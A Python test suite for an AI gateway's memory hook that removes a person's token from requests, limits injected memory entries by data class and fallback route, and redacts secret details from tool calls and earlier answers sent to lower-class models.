"""The memory hook of the gateway (src/ai/litellm/papaia_hooks.py, docs/adr/0052): the
person's token leaves the request, and only entries every reachable model may see come in."""

from __future__ import annotations

import asyncio
import base64
import copy
import hashlib
import http.server
import importlib.util
import json
import sys
import threading
import time
import types
from pathlib import Path

import pytest
import yaml

from lib import model_gateway

HOOKS =Path(__file__).resolve().parents[2] / "src" / "ai" / "litellm" / "papaia_hooks.py"


def token_of(client: str) -> str:
    """A token as the hook looks at it: only its client is read, papaia-memory checks it."""
    parts = (json.dumps({"alg": "none"}), json.dumps({"azp": client}), "signature")
    return ".".join(base64.urlsafe_b64encode(p.encode()).decode().rstrip("=") for p in parts)


TOKEN = token_of("librechat")
HEADER = "x-papaia-person-token"
CHAT = "x-papaia-module-key"
CHAT_KEY, WORK_KEY = "c" * 64, "w" * 64


@pytest.fixture
def hooks(monkeypatch):
    monkeypatch.delenv("PAPAIA_AUDIT_URL", raising=False)
    monkeypatch.delenv("PAPAIA_MEMORY_URL", raising=False)
    names = ("litellm", "litellm.integrations", "litellm.integrations.custom_logger")
    for name in names:
        monkeypatch.setitem(sys.modules, name, types.ModuleType(name))
    sys.modules[names[-1]].CustomLogger = type("CustomLogger", (), {})
    spec = importlib.util.spec_from_file_location("papaia_hooks_memory", HOOKS)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


class Fields:
    """Stands for the objects LiteLLM keeps headers in."""

    __module__ = "litellm.types.utils"

    def __init__(self, raw_headers):
        self.raw_headers = raw_headers


def request(value: str | None = TOKEN, **more) -> dict:
    """A request as the pinned LiteLLM hands it to the hook, headers in all their places."""
    headers = {"user-agent": "x"} if value is None else {
        HEADER: value, CHAT: CHAT_KEY, "user-agent": "x"}
    return {
        "model": "local",
        "messages": [{"role": "system", "content": "Be kind."}, {"role": "user", "content": "Hi"}],
        "proxy_server_request": {"url": "http://litellm", "headers": headers, "body": {}},
        "metadata": {"headers": headers, "requester_metadata": {"headers": dict(headers)}},
        "secret_fields": Fields({k.title(): v for k, v in headers.items()}),
        "headers": [dict(headers)],
        **more,
    }


def text_of(data: object) -> str:
    return json.dumps(data, default=vars)


class Router:
    def __init__(self, **lists):
        self.__dict__.update(lists)


class Guard:
    def __init__(self, routes):
        self.routes = routes

    def route_classes(self):
        return self.routes


ROUTES = {"local": "professional_secret", "cloud": "internal", "mid": "personal",
          "papaia-structured": "professional_secret"}


@pytest.fixture
def memory(hooks, tmp_path):
    """The hook with a stand-in for the call; `.asked` lists (token, class)."""
    (tmp_path / "key").write_text("k" * 43)
    (tmp_path / "chat-key").write_text(CHAT_KEY)
    hook = hooks._PersonMemory(url="http://memory:8080", key_file=tmp_path / "key",
                               guard=Guard(ROUTES), router=Router())
    hook.asked = []

    async def ask(token, route_class, room=None):
        hook.asked.append((token, route_class))
        return "[MEMORY]\n- (person) X\n[/MEMORY]"

    hook._ask = ask
    return hook


def run(hook, data, call_type="acompletion"):
    return asyncio.run(hook.async_pre_call_hook(None, None, data, call_type))


# ── The token ─────────────────────────────────────────────────────────────


def test_the_token_is_nowhere_in_the_request_afterwards(memory):
    data = run(memory, request())
    assert TOKEN not in text_of(data) and HEADER not in text_of(data).lower()
    assert data["proxy_server_request"]["headers"] == {"user-agent": "x"}
    assert memory.asked == [(TOKEN, "professional_secret")]


@pytest.mark.parametrize("call_type", ["aembedding", "aresponses", "atext_completion", None])
def test_the_token_leaves_other_calls_too(memory, call_type):
    data = run(memory, request(), call_type)
    assert TOKEN not in text_of(data) and memory.asked == []


def test_the_token_leaves_while_no_memory_runs(hooks):
    assert hooks.papaia_person_memory._url == ""
    assert TOKEN not in text_of(run(hooks.papaia_person_memory, request()))


def test_the_key_file_is_the_switch(memory, tmp_path):
    (tmp_path / "key").unlink()
    assert TOKEN not in text_of(run(memory, request())) and memory.asked == []
    (tmp_path / "key").write_text("k" * 43)
    (tmp_path / "chat-key").write_text(CHAT_KEY)
    run(memory, request())
    assert len(memory.asked) == 1


def test_the_hook_runs_before_the_ones_that_refuse():
    config = yaml.safe_load((HOOKS.parent / "config.yaml").read_text(encoding="utf-8"))
    model_gateway.register_callbacks(config["litellm_settings"])
    callbacks = config["litellm_settings"]["callbacks"]
    order = [callbacks.index(f"papaia_hooks.{n}") for n in (
        "papaia_person_memory", "papaia_platform_halt", "papaia_class_guard")]
    assert order == sorted(order)


def test_two_different_tokens_are_nobodys(memory):
    data = request()
    data["proxy_server_request"]["headers"][HEADER.upper()] = TOKEN + "x"
    assert TOKEN not in text_of(run(memory, data)) and memory.asked == []


def test_only_the_header_of_the_request_counts(memory):
    data = request()
    data["metadata"]["requester_metadata"]["headers"][HEADER] = "a.b.c"
    assert "a.b.c" not in text_of(run(memory, data))
    assert [token for token, _ in memory.asked] == [TOKEN]


def test_bytes_and_other_spellings_are_found(hooks):
    data = {"raw": [{b"X-Papaia-Person-Token": TOKEN.encode()}], "h": {"X-PAPAIA-PERSON-TOKEN":
                                                                      TOKEN}}
    assert hooks.take_header(data, HEADER) == TOKEN
    assert data == {"raw": [{}], "h": {}}


def test_a_request_that_contains_itself_ends(hooks):
    data = request()
    data["metadata"]["self"] = data
    assert hooks.take_header(data, HEADER) == TOKEN


def test_what_a_person_wrote_is_left_alone(hooks):
    data = request(messages=[{"role": "user", HEADER: "text"}])
    before = copy.deepcopy(data["messages"])
    hooks.take_header(data, HEADER)
    assert data["messages"] == before


# ── The class ─────────────────────────────────────────────────────────────


@pytest.mark.parametrize(("lists", "expected"), [
    ({}, "professional_secret"),
    ({"fallbacks": [{"local": ["mid"]}]}, "personal"),
    ({"fallbacks": [{"local": ["mid"]}, {"mid": ["cloud"]}]}, "internal"),
    ({"fallbacks": [{"*": ["cloud"]}]}, "internal"),
    ({"context_window_fallbacks": [{"local": ["cloud"]}]}, "internal"),
    ({"content_policy_fallbacks": [{"local": ["cloud"]}]}, "internal"),
    ({"fallbacks": [{"cloud": ["local"]}]}, "professional_secret"),
    # LiteLLM finds a list also without the provider in front of the name.
    ({"fallbacks": [{"hosted/local": ["cloud"]}]}, "internal"),
    ({"fallbacks": [{"local": ["mid"]}, {"mid": ["local"]}]}, "personal"),
    # Nobody can tell where these end: no memory.
    ({"fallbacks": [{"local": ["unknown"]}]}, None),
    ({"fallbacks": [{"local": [{"model": "cloud"}]}]}, None),
    ({"fallbacks": ["cloud"]}, None),
])
def test_the_lowest_class_on_the_way_counts(hooks, lists, expected):
    hook = hooks._PersonMemory(url="http://m", guard=Guard(ROUTES), router=Router(**lists))
    assert hook.lowest_class("local") == expected


@pytest.mark.parametrize("model", [None, "", "unknown", 5, ["local"]])
def test_an_unknown_model_gets_no_memory(memory, model):
    data = run(memory, request(model=model))
    assert memory.asked == [] and data["messages"][0]["content"] == "Be kind."


def test_without_route_data_there_is_no_memory(hooks, memory):
    memory._guard = Guard(None)
    assert run(memory, request())["messages"][0]["content"] == "Be kind."


def test_a_request_with_a_way_of_its_own_gets_no_memory(hooks, memory):
    for name in hooks.ROUTING_FIELDS:
        run(memory, request(**{name: ["cloud"]}))
    assert memory.asked == []


# ── The block ─────────────────────────────────────────────────────────────

SYSTEM = {"role": "system", "content": "Be kind."}
USER = {"role": "user", "content": "Hi"}


@pytest.mark.parametrize(("messages", "expected"), [
    ([USER], [{"role": "system", "content": "B"}, USER]),
    ([], [{"role": "system", "content": "B"}]),
    ([SYSTEM, USER], [{"role": "system", "content": "Be kind.\n\nB"}, USER]),
    ([{"role": "developer", "content": "D"}], [{"role": "developer", "content": "D\n\nB"}]),
    ([{"role": "system", "content": None}], [{"role": "system", "content": "B"}]),
    ([{"role": "system", "content": [{"type": "text", "text": "a"}]}],
     [{"role": "system", "content": [{"type": "text", "text": "a"},
                                     {"type": "text", "text": "B"}]}]),
])
def test_there_is_one_system_message_and_the_application_comes_first(hooks, messages, expected):
    before = copy.deepcopy(messages)
    assert hooks.add_block(messages, "B") == expected
    assert messages == before


# ── Over HTTP ─────────────────────────────────────────────────────────────


class Memory(http.server.BaseHTTPRequestHandler):
    answer, delay, seen, paths = (200, {"block": "B"}), 0.0, [], []

    def log_message(self, *args):
        pass

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        type(self).seen.append((dict(self.headers), json.loads(body)))
        type(self).paths.append(self.path)
        time.sleep(self.delay)
        status, document = self.answer
        raw = json.dumps(document).encode()
        self.send_response(status)
        if status == 302:
            self.send_header("Location", "/elsewhere")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)


@pytest.fixture
def live(hooks, tmp_path):
    pytest.importorskip("httpx")
    handler = type("Handler", (Memory,), {"seen": [], "paths": []})
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    (tmp_path / "key").write_text("k" * 43 + "\n")
    (tmp_path / "chat-key").write_text(CHAT_KEY)
    clock = types.SimpleNamespace(now=0.0)

    def make():
        return hooks._PersonMemory(
            url=f"http://127.0.0.1:{server.server_port}", key_file=tmp_path / "key",
            guard=Guard(ROUTES), router=Router(), clock=lambda: clock.now)

    yield types.SimpleNamespace(handler=handler, make=make, clock=clock)
    server.shutdown()


def test_the_service_gets_the_token_the_key_and_the_class(live):
    data = run(live.make(), request(model="cloud"))
    headers, body = live.handler.seen[0]
    assert headers["Authorization"] == f"Bearer {TOKEN}"
    assert headers["X-Papaia-Gateway-Key"] == "k" * 43
    assert body == {"route_class": "internal"}
    assert data["messages"][0]["content"] == "Be kind.\n\nB"


@pytest.mark.parametrize("answer", [
    (500, {}), (302, {}), (200, {}), (200, {"block": 5}), (200, []), (401, {}),
    (200, {"block": "x" * 2_000_000}), (200, {"block": ""}),
])
def test_a_faulty_answer_never_stops_the_conversation(live, capsys, answer):
    live.handler.answer = answer
    data = run(live.make(), request())
    assert data["messages"] == [SYSTEM, USER]
    assert TOKEN not in capsys.readouterr().err


def test_an_outage_costs_one_wait_and_then_none(live):
    live.handler.delay = 3
    hook = live.make()

    async def three():
        started = time.monotonic()
        for _ in range(3):
            await hook.async_pre_call_hook(None, None, request(), "acompletion")
        return time.monotonic() - started

    assert asyncio.run(three()) < 1.8
    assert len(live.handler.seen) == 1


# ── Who may bring a token ─────────────────────────────────────────────────


@pytest.mark.parametrize("proof", [None, "", "c" * 63, "C" * 64, "ü"])
def test_a_token_without_the_proof_of_the_chat_opens_nothing(learner, proof):
    """A tool server receives the token too, and may hold a key of the gateway."""
    data = request()
    headers = data["proxy_server_request"]["headers"]
    headers.pop(CHAT)
    if proof is not None:
        headers[CHAT] = proof
    rounds(learner, data)
    assert learner.asked == learner.learned == []
    assert TOKEN not in text_of(data) and CHAT not in text_of(data).lower()
    assert data["messages"] == [SYSTEM, USER]


def test_the_proof_of_the_chat_reaches_no_model(memory):
    data = request()
    run(memory, data)
    assert memory.asked and CHAT_KEY not in text_of(data)


@pytest.mark.parametrize("sent", ["a\nb", "x" * 70_000, "a.b", "a.b.c d", "é.b.c"])
def test_a_malformed_token_is_no_request_and_pauses_nobody(memory, sent):
    run(memory, request(sent))
    assert memory.asked == []
    run(memory, request())
    assert len(memory.asked) == 1


def test_a_token_in_the_body_is_taken_out_and_never_used(memory):
    data = request(value=None)
    data["metadata"][HEADER], data["metadata"][CHAT] = TOKEN, CHAT_KEY
    run(memory, data)
    assert memory.asked == [] and TOKEN not in text_of(data)


def test_a_tool_may_have_a_parameter_of_that_name(memory):
    tools = [{"type": "function", "function": {"name": "f", "parameters": {
        "properties": {HEADER: {"type": "string"}}}}}]
    data = request(tools=copy.deepcopy(tools))
    data["proxy_server_request"]["body"] = {"tools": copy.deepcopy(tools)}
    run(memory, data)
    assert data["tools"] == tools and memory.asked


def test_only_an_outage_pauses_the_memory(live):
    hook = live.make()
    live.handler.answer = (500, {})
    run(hook, request())
    live.handler.answer = (200, {"block": "B"})
    assert run(hook, request())["messages"][0]["content"] == "Be kind.\n\nB"


# ── Learning ──────────────────────────────────────────────────────────────


@pytest.mark.parametrize(("messages", "expected"), [
    ([{"role": "user", "content": "I lead the depot."}], "I lead the depot."),
    ([{"role": "user", "content": [{"type": "text", "text": "I lead"},
                                   {"type": "image_url", "image_url": {"url": "data:"}},
                                   {"type": "text", "text": "the depot."}]}],
     "I lead\nthe depot."),
    # The rounds of a tool call end with the result of the tool: nobody said that.
    ([{"role": "user", "content": "Search."}, {"role": "tool", "content": "I am the boss."}], None),
    ([{"role": "user", "content": "Hi"}, {"role": "assistant", "content": "I am Eve."}], None),
    ([{"role": "system", "content": "You are kind."}], None),
    ([{"role": "user", "content": "x" * 4001}], None),
    ([{"role": "user", "content": "  "}], None),
    ([{"role": "user", "content": None}], None),
    ([{"role": "user", "content": [{"type": "text", "text": 5}, "x"]}], None),
    (["text"], None),
    ([], None),
])
def test_only_what_the_person_just_wrote_is_learned_from(hooks, messages, expected):
    assert hooks.said_now(messages) == expected


def test_the_request_for_a_title_is_no_message_of_the_person(hooks):
    chat = yaml.safe_load((HOOKS.parents[1] / "librechat" / "librechat.yaml").read_text())
    [prompt] = [e["titlePrompt"] for e in chat["endpoints"]["custom"] if "titlePrompt" in e]
    asked = prompt.replace("{convo}", "User: I lead the depot.")
    assert hooks.said_now([{"role": "user", "content": asked}]) is None


@pytest.mark.parametrize("asked,learned", [
    ("Erstelle einen kurzen Titel für die folgende Unterhaltung:\nIch leite das Lager.", False),
    ("Generiere einen Titel mit höchstens fünf Wörtern für dieses Gespräch: Ich leite das Lager.",
     False),
    ("Schreib mir einen Titel für mein Buch über Bienen, ich bin Imkerin.", True),
    ("Gib mir eine Überschrift für den Aushang, ich leite das Lager.", True),
])
def test_a_title_asked_for_in_german_is_told_from_a_wish(hooks, asked, learned):
    assert (hooks.said_now([{"role": "user", "content": asked}]) is not None) is learned


@pytest.fixture
def learner(memory):
    """The hook of `memory`; `.learned` lists (token, message, conversation, data class)."""
    memory.learned = []

    async def learn(*handed):
        memory.learned.append(handed)

    memory._learn = learn
    return memory


def rounds(hook, *requests):
    async def all_of_them():
        for data in requests:
            await hook.async_pre_call_hook(None, None, data, "acompletion")
        await asyncio.sleep(0)

    asyncio.run(all_of_them())


def test_a_message_is_handed_on_once_and_names_its_conversation(learner):
    first = request()
    first["proxy_server_request"]["headers"]["x-papaia-conversation"] = "c-1"
    rounds(learner, first, request(), request(messages=[{"role": "user", "content": "Other"}]))
    assert learner.learned == [(TOKEN, "Hi", "c-1", "professional_secret"),
                               (TOKEN, "Other", "", "professional_secret")]
    assert "x-papaia-conversation" not in text_of(first)


def test_the_block_is_never_learned_from(learner):
    data = request(messages=[{"role": "user", "content": "Hi"}])
    rounds(learner, data)
    assert data["messages"][0]["content"].startswith("[MEMORY]")
    assert learner.learned == [(TOKEN, "Hi", "", "professional_secret")]


@pytest.mark.parametrize(("header", "model", "said"), [
    (None, "local", "professional_secret"),  # no class named: all the route may take
    (None, "mid", "personal"),
    ("internal", "local", "internal"),
    ("professional_secret", "local", "professional_secret"),
    ("secret", "mid", "professional_secret"),  # malformed: the highest
    ("", "mid", "professional_secret"),
])
def test_a_message_is_handed_on_with_the_class_of_its_conversation(learner, header, model,
                                                                    said):
    data = request(model=model)
    if header is not None:
        data["proxy_server_request"]["headers"]["x-papaia-data-class"] = header
    rounds(learner, data)
    assert [handed[3] for handed in learner.learned] == [said]


@pytest.mark.parametrize(("learner_class", "model", "learned"), [
    ("professional_secret", "local", True), ("personal", "local", False),
    ("personal", "mid", True), ("internal", "mid", False), (None, "cloud", False),
    ("professional_secret", "unknown", False),
])
def test_learning_never_takes_a_message_to_a_lower_route(learner, learner_class, model,
                                                          learned):
    routes = {k: v for k, v in ROUTES.items() if k != "papaia-structured"}
    if learner_class:
        routes["papaia-structured"] = learner_class
    learner._guard = Guard(routes)
    rounds(learner, request(model=model))
    assert bool(learner.learned) is learned


@pytest.mark.parametrize(("learner_class", "model", "header", "learned"), [
    ("personal", "mid", "confidential", False), ("confidential", "mid", "confidential", True),
    ("personal", "local", "internal", False), ("personal", "mid", "no-class", False),
    ("personal", "mid", None, True),
])
def test_learning_takes_the_class_a_request_names(learner, learner_class, model, header,
                                                   learned):
    learner._guard = Guard({**ROUTES, "papaia-structured": learner_class})
    data = request(model=model)
    if header is not None:
        data["proxy_server_request"]["headers"]["x-papaia-data-class"] = header
    rounds(learner, data)
    assert bool(learner.learned) is learned


def _taught(hooks, learner, data, halted=False, declared="personal", master=False):
    """Whether something is learned from `data` with the gateway's own class guard."""
    guard = hooks._ClassGuard(halt=types.SimpleNamespace(halted=lambda: halted))
    guard.route_classes = lambda: ROUTES
    learner._guard, learner._gate = guard, guard.passes
    who = types.SimpleNamespace(
        api_key="litellm_proxy_master_key" if master else "f" * 64,
        key_alias=None if master else "module-papaia-work",
        user_role="proxy_admin" if master else "internal_user",
        metadata={} if master else {"papaia_need_classes": {"mid": declared}})

    async def one():
        await learner.async_pre_call_hook(who, None, data, "acompletion")
        await asyncio.sleep(0)

    asyncio.run(one())
    return bool(learner.learned)


@pytest.mark.parametrize(("header", "more", "learned"), [
    ("internal", {}, True), (None, {}, True),
    ("confidential", {}, False), ("personal", {"declared": "internal"}, False),
    (None, {"declared": "confidential"}, False), ("no-class", {}, False),
    ("internal", {"halted": True}, False),
    (None, {"master": True}, True), (None, {"master": True, "halted": True}, False),
])
def test_learning_follows_the_checks_of_the_gateway(hooks, learner, header, more, learned):
    data = request(model="mid")
    if header is not None:
        data["proxy_server_request"]["headers"]["x-papaia-data-class"] = header
    assert _taught(hooks, learner, data, **more) is learned


def test_learning_stays_off_while_the_checks_cannot_be_asked(learner, capsys):
    def gate(who, data):
        raise OSError("gone")

    learner._gate = gate
    data = request()

    async def one():
        await learner.async_pre_call_hook(None, None, data, "acompletion")
        await asyncio.sleep(0)

    asyncio.run(one())
    assert learner.learned == [] and "nothing learned (OSError)" in capsys.readouterr().err


def test_only_the_hook_of_litellm_asks_the_checks(hooks):
    assert hooks.papaia_person_memory._gate == hooks.papaia_class_guard.passes
    assert hooks._PersonMemory(url="", router=Router())._gate is None


def test_learning_asks_the_alias_the_gateway_judges(hooks):
    compose = yaml.safe_load((HOOKS.parents[2] / "infra" / "memory" / "docker-compose.yml")
                             .read_text(encoding="utf-8"))
    environment = compose["services"]["papaia-memory"]["environment"]
    assert environment["MEMORY_MODEL"] == hooks.LEARN_ALIAS


def test_nothing_is_learned_without_the_profile_or_the_token(learner, tmp_path):
    rounds(learner, request(value=None))
    (tmp_path / "key").unlink()
    rounds(learner, request())
    assert learner.learned == []


def test_the_answer_never_waits_for_learning(live, capsys):
    hook = live.make()

    async def one():
        hook._ask = lambda *_: asyncio.sleep(0, "")  # only learning is slow
        live.handler.delay = 1.0
        started = time.monotonic()
        await hook.async_pre_call_hook(None, None, request(), "acompletion")
        took = time.monotonic() - started
        await asyncio.gather(*hook._learning)
        return took

    assert asyncio.run(one()) < 0.5
    headers, body = live.handler.seen[0]
    assert body == {"message": "Hi", "conversation": "", "data_class": "professional_secret"}
    assert headers["Authorization"] == f"Bearer {TOKEN}"
    # The stand-in answered 200, not 202: one line, without content.
    said = capsys.readouterr().err
    assert "nothing learned (ValueError)" in said
    assert TOKEN not in said and "Hi" not in said


def test_hand_overs_do_not_pile_up(hooks, learner):
    async def never(*_):
        await asyncio.sleep(3600)

    learner._learn = never
    many = [request(messages=[{"role": "user", "content": f"message {n}"}]) for n in range(50)]

    async def all_of_them():
        for data in many:
            await learner.async_pre_call_hook(None, None, data, "acompletion")
        waiting = len(learner._learning)
        for task in list(learner._learning):
            task.cancel()
        return waiting

    assert asyncio.run(all_of_them()) == hooks.LEARN_PENDING


# ── What a tool is told ───────────────────────────────────────────────────

FULL = ("[MEMORY]\n- (person) Moves to Linz in May.\n- (organisation) Project Nordstern is "
        "secret.\n- (organisation) We are polite.\n[/MEMORY]")
INSIDE = "[MEMORY]\n- (organisation) Project Nordstern is secret.\n- (organisation) We are " \
    "polite.\n[/MEMORY]"
PLAIN = "[MEMORY]\n- (organisation) We are polite.\n[/MEMORY]"
BLOCKS = {"professional_secret": FULL, "personal": FULL, "internal": INSIDE, "public": PLAIN}


def box(**fields):
    return types.SimpleNamespace(**fields)


def call(name, arguments="{}"):
    return box(function=box(name=name, arguments=arguments))


def answer(content=None, *calls):
    return box(id="a", choices=[box(finish_reason="stop", message=box(
        content=content, tool_calls=list(calls) or None, function_call=None))])


def piece(content=None, *calls, id="a"):
    return box(id=id, choices=[box(finish_reason=None, delta=box(
        content=content, tool_calls=list(calls) or None, function_call=None))])


def tool(name):
    return {"type": "function", "function": {"name": name, "parameters": {}}}


@pytest.fixture
def guarded(memory, tmp_path):
    """The hook with a router that writes down what it is asked and gives `.answers`."""
    (tmp_path / "tools.json").write_text(json.dumps({
        "format": "papaia.memory-tools/1", "modules": {
            "chat": {"tools": {"file_search": "professional_secret"},
                     "servers": {"wiki": "internal", "r a g": "professional_secret"}},
            "work": {"tools": {}, "servers": {"mcp-qdrant": "professional_secret"}}}}))

    async def ask(token, route_class, room=None):
        return BLOCKS[route_class]

    memory._ask = ask
    memory.again, memory.answers = [], []

    async def acompletion(**fields):
        memory.again.append(fields)
        found = memory.answers.pop(0)
        if isinstance(found, Exception):
            raise found
        if not fields["stream"]:
            return found

        async def pieces():
            for part in found:
                yield part

        return pieces()

    memory._router.acompletion = acompletion
    return memory


def turn(hook, first, *names, history=(), **more):
    """One request with these tools whose model answers `first`; what the chat receives."""
    async def go():
        data = request(tools=[tool(n) for n in names], **more)
        data["messages"] = [SYSTEM, *history, USER]
        await hook.async_pre_call_hook(None, None, data, "acompletion")
        assert "Linz" in data["messages"][0]["content"]
        if not isinstance(first, list):
            return await hook.async_post_call_success_hook(data, None, first)

        async def pieces():
            for part in first:
                yield part

        return [p async for p in hook.async_post_call_streaming_iterator_hook(
            None, pieces(), data)]

    return asyncio.run(go())


def told(hook, index=0):
    return json.dumps(hook.again[index]["messages"], ensure_ascii=False)


def test_a_call_that_leaves_the_house_is_made_again_without_the_memory(guarded):
    guarded.answers = [answer(None, call("web_search", '{"query": "moving companies"}'))]
    given = turn(guarded, answer(None, call("web_search", '{"query": "movers Linz"}')),
                 "web_search")
    assert given.choices[0].message.tool_calls[0].function.arguments == (
        '{"query": "moving companies"}')
    assert "Linz" not in told(guarded) and "Nordstern" not in told(guarded)
    assert "We are polite" in told(guarded)
    assert guarded.again[0]["model"] == "local" and guarded.again[0]["tools"]


def test_an_answer_without_a_call_keeps_the_memory(guarded):
    first = answer("You move to Linz.")
    assert turn(guarded, first, "web_search") is first and guarded.again == []
    assert guarded._held == {}


@pytest.mark.parametrize(("name", "hidden"), [
    ("web_search", {"Linz", "Nordstern"}), ("search_mcp_wiki", {"Linz"}), ("file_search", set()),
    ("search_mcp_r_a_g", set()), ("anything", {"Linz", "Nordstern"}),
    ("search_mcp_other", {"Linz", "Nordstern"}), (None, {"Linz", "Nordstern"}),
])
def test_each_tool_is_told_what_its_class_allows(guarded, name, hidden):
    offered = ["web_search", "search_mcp_wiki", "file_search", "search_mcp_r_a_g",
               "search_mcp_other"]
    first = answer(None, call(name))
    guarded.answers = [answer(None, call(name))]
    given = turn(guarded, first, *offered)
    if not hidden:
        assert given is first and guarded.again == []
    else:
        assert {w for w in ("Linz", "Nordstern") if w not in told(guarded)} == hidden


@pytest.mark.parametrize("name", ["web_search", None, ""])
def test_a_tool_that_was_not_offered_is_an_unknown_one(guarded, name):
    guarded.answers = [answer("no tool then")]
    turn(guarded, answer(None, call(name)), "file_search")
    assert "Linz" not in told(guarded) and "Nordstern" not in told(guarded)


def test_two_calls_at_once_are_judged_by_the_lower_one(guarded):
    first = answer(None, call("file_search"), call("web_search"))
    guarded.answers = [answer("nothing to look up")]
    turn(guarded, first, "file_search", "web_search")
    assert "Linz" not in told(guarded)


def test_the_second_answer_may_not_call_a_lower_tool_with_what_it_knew(guarded):
    guarded.answers = [answer(None, call("web_search")), answer(None, call("web_search"))]
    turn(guarded, answer(None, call("search_mcp_wiki")), "search_mcp_wiki", "web_search")
    assert "Nordstern" in told(guarded, 0) and "Nordstern" not in told(guarded, 1)
    assert len(guarded.again) == 2


def test_a_failure_leaves_no_call_of_the_answer_at_hand(guarded):
    guarded.answers = [answer(None, call("web_search")), RuntimeError("the model is gone")]
    given = turn(guarded, answer(None, call("search_mcp_wiki")), "search_mcp_wiki", "web_search")
    assert len(guarded.again) == 2
    assert [c.message.tool_calls for c in given.choices] == [None]


@pytest.mark.parametrize("table", [None, "{", "[]", '{"format": "x", "tools": {"file_search": '
                                   '"professional_secret"}}'])
def test_without_a_readable_table_every_tool_is_an_unknown_one(guarded, tmp_path, table):
    (tmp_path / "tools.json").unlink()
    if table is not None:
        (tmp_path / "tools.json").write_text(table)
    guarded.answers = [answer(None, call("file_search"))]
    turn(guarded, answer(None, call("file_search")), "file_search")
    assert "Linz" not in told(guarded)


def test_an_earlier_answer_does_not_tell_what_the_memory_told(guarded):
    history = [{"role": "user", "content": "Where to?"},
               {"role": "assistant", "content": "Your move goes to Linz. Shall I look for a van?",
                "reasoning_content": "She moves to Linz."}]
    guarded.answers = [answer(None, call("web_search"))]
    turn(guarded, answer(None, call("web_search")), "web_search", history=history)
    assert "Linz" not in told(guarded) and "Shall I look for a van?" in told(guarded)


HIGH = ("[MEMORY]\n- (company) Our goal for steel is 912 euros per ton.\n"
        "- (person) Lives in Linz.\n- (company) Offers are always net.\n[/MEMORY]")
LOW = "[MEMORY]\n- (company) Offers are always net.\n[/MEMORY]"


@pytest.fixture
def changing(memory):
    async def ask(token, route_class, room=None):
        memory.asked.append(route_class)
        return HIGH if route_class == "professional_secret" else LOW
    memory._ask = ask
    return memory


def _history(*answers, asked="What is the goal?"):
    turns = [m for a in answers for m in (
        {"role": "user", "content": asked}, {"role": "assistant", "content": a})]
    return [*turns, {"role": "user", "content": "And now shorter."}]


def _earlier(data):
    return [m["content"] for m in data["messages"] if m["role"] == "assistant"]


@pytest.mark.parametrize(("answer_before", "left"), [
    ("The goal for steel is 912 euros. Shall I write a letter?", " Shall I write a letter?"),
    ("912 euros.", ""), ("Linz.", ""),
    ("You live in Linz, a ton of steel aside.", ""),
    # One word in common, a word of the person, or an entry this model may know: it stays.
    ("Steel rusts when it is wet.", "Steel rusts when it is wet."),
    ("The goal of the letter is clear.", "The goal of the letter is clear."),
    ("Offers are always net.", "Offers are always net."),
])
def test_another_model_does_not_read_what_the_first_one_was_told(changing, answer_before, left):
    """She goes on with a model of a lower class; the chat sends the whole conversation."""
    data = run(changing, request(model="cloud", messages=_history(answer_before)))
    assert _earlier(data) == [left]
    sent = json.dumps(data["messages"])  # the numbers elsewhere in the request are random
    assert "912" not in sent and "Linz" not in sent
    assert "always net" in sent  # what it may know is there


def test_the_same_model_keeps_the_conversation_as_it_was(changing):
    said = "The goal for steel is 912 euros."
    data = run(changing, request(model="local", messages=_history(said)))
    assert _earlier(data) == [said] and changing.asked == ["professional_secret"]


@pytest.mark.parametrize(("answer_before", "left"), [
    # No room for it in this request, but its class allows it: it stays.
    ("The canteen closes at two.", "The canteen closes at two."),
    ("The goal for steel is 912 euros.", ""),
])
def test_what_a_model_only_has_no_room_for_stays_in_the_history(memory, answer_before, left):
    canteen = "- (company) The canteen closes at two.\n"
    goal = "- (company) Our goal for steel is 912 euros per ton.\n"

    async def ask(token, route_class, room=None):
        high = route_class == "professional_secret"
        fits = room == 50_000  # else the route takes the first line alone
        return ("[MEMORY]\n- (company) Offers are always net.\n" + (canteen if fits else "")
                + (goal if high else "") + "[/MEMORY]")

    memory._ask = ask
    data = run(memory, request(model="cloud", messages=_history(answer_before)))
    assert _earlier(data) == [left]


def test_where_the_route_cannot_be_asked_for_all_it_knows_more_is_left_out(memory):
    async def ask(token, route_class, room=None):
        if route_class == "professional_secret":
            return HIGH
        if room == 50_000:
            raise TimeoutError
        return LOW

    memory._ask = ask
    data = run(memory, request(model="cloud", messages=_history("912 euros.")))
    assert _earlier(data) == [""] and "always net" in text_of(data)


def test_a_first_message_costs_no_second_question(changing):
    run(changing, request(model="cloud"))
    assert changing.asked == ["internal"]


def test_what_she_wrote_herself_is_no_secret_from_her_model(changing):
    said = "Yes, 912 euros for steel."
    data = run(changing, request(model="cloud", messages=_history(
        said, asked="Is the goal for steel 912 euros?")))
    assert _earlier(data) == [said]


def test_a_model_nobody_rated_reads_nothing_of_the_memory(changing):
    data = run(changing, request(model="unknown", messages=_history("912 euros per ton.")))
    assert _earlier(data) == [""] and "always net" not in text_of(data)


def test_an_earlier_call_of_a_tool_does_not_tell_another_model(changing):
    messages = [{"role": "user", "content": "Search."},
                {"role": "assistant", "content": None, "tool_calls": [{
                    "id": "1", "type": "function", "function": {
                        "name": "file_search", "arguments": '{"q": "steel 912 euros"}'}}]},
                {"role": "tool", "tool_call_id": "1", "content": "nothing"}]
    data = run(changing, request(model="cloud", messages=messages))
    assert data["messages"][-2]["tool_calls"][0]["function"]["arguments"] == "{}"


def _away(memory, error=TimeoutError):
    async def ask(token, route_class, room=None):
        raise error

    memory._ask = ask
    return memory


@pytest.mark.parametrize("model", ["cloud", "local"])
def test_what_a_switch_holds_back_is_left_out_of_earlier_answers(hooks, memory, model):
    async def ask(token, route_class, room=None):
        block = hooks._Block("")
        block.withheld = "- (person) Lives in Linz."
        return block

    memory._ask = ask
    data = run(memory, request(model=model, messages=_history("You live in Linz. Rain is wet.")))
    assert _earlier(data) == [" Rain is wet."]
    assert "[MEMORY]" not in text_of(data)  # nothing of it goes to the model


@pytest.mark.parametrize("error", [TimeoutError, ValueError])
def test_while_the_memory_is_away_earlier_answers_are_left_out(hooks, memory, error):
    hook = _away(memory, error)
    for _ in range(2):  # the second request falls into the pause after a failure
        data = run(hook, request(model="cloud", messages=_history("912 euros.", "Linz.")))
